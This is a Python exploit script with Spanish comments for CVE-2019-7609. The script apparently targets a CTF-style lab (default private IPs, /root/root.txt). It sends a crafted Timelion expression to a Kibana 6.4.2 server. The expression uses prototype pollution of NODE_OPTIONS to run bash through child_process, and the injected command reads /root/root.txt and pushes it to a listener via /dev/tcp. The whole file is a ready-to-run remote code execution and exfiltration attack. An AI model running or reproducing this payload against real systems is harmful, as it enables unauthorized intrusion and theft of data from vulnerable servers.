"""Explotación CVE-2019-7609 Kibana 6.4.2 - payload JSON construido manualmente."""
import sys, requests

TARGET = sys.argv[1] if len(sys.argv) > 1 else 'http://10.80.173.184:5601'
LHOST = sys.argv[2] if len(sys.argv) > 2 else '192.168.130.56'
LPORT = sys.argv[3] if len(sys.argv) > 3 else '8080'

# Comando: leer /root/root.txt y enviarlo al listener TCP
cmd = f"cat /root/root.txt > /dev/tcp/{LHOST}/{LPORT}"

# Payload Timelion exacto del CVE-2019-7609
# Construimos el JSON manualmente para control total del escapado
# La expresión JS usa comillas dobles para require y exec, comillas simples para bash -c
timelion_expr = ('.es(*).props(label.__proto__.env.AAAA='
                 '"require(\\'child_process\\').exec(\\'bash -c \\\\"'
                 + cmd + '\\\\"\\');process.exit()//\')'
                 '.props(label.__proto__.env.NODE_OPTIONS=\\'--require /proc/self/environ\\')')

# Construir JSON manualmente
body = '{"sheets":["' + timelion_expr.replace('"', '\\"') + '"],"time":{"from":"now-15m","to":"now"}}'

print('[*] Objetivo:', TARGET)
print('[*] LHOST:', LHOST, 'LPORT:', LPORT)
print('[*] Comando:', cmd)
print('[*] Payload:', timelion_expr[:200], '...')
print('[*] Body:', body[:200], '...')

headers = {'User-Agent': 'Mozilla/5.0', 'Content-Type': 'application/json', 'kbn-xsrf': 'true'}

try:
    r = requests.post(TARGET + '/api/timelion/run', data=body, timeout=20, headers=headers)
    print(f'[*] HTTP {r.status_code} | {r.text[:500]}')
except Exception as e:
    print('[!] Error:', e)
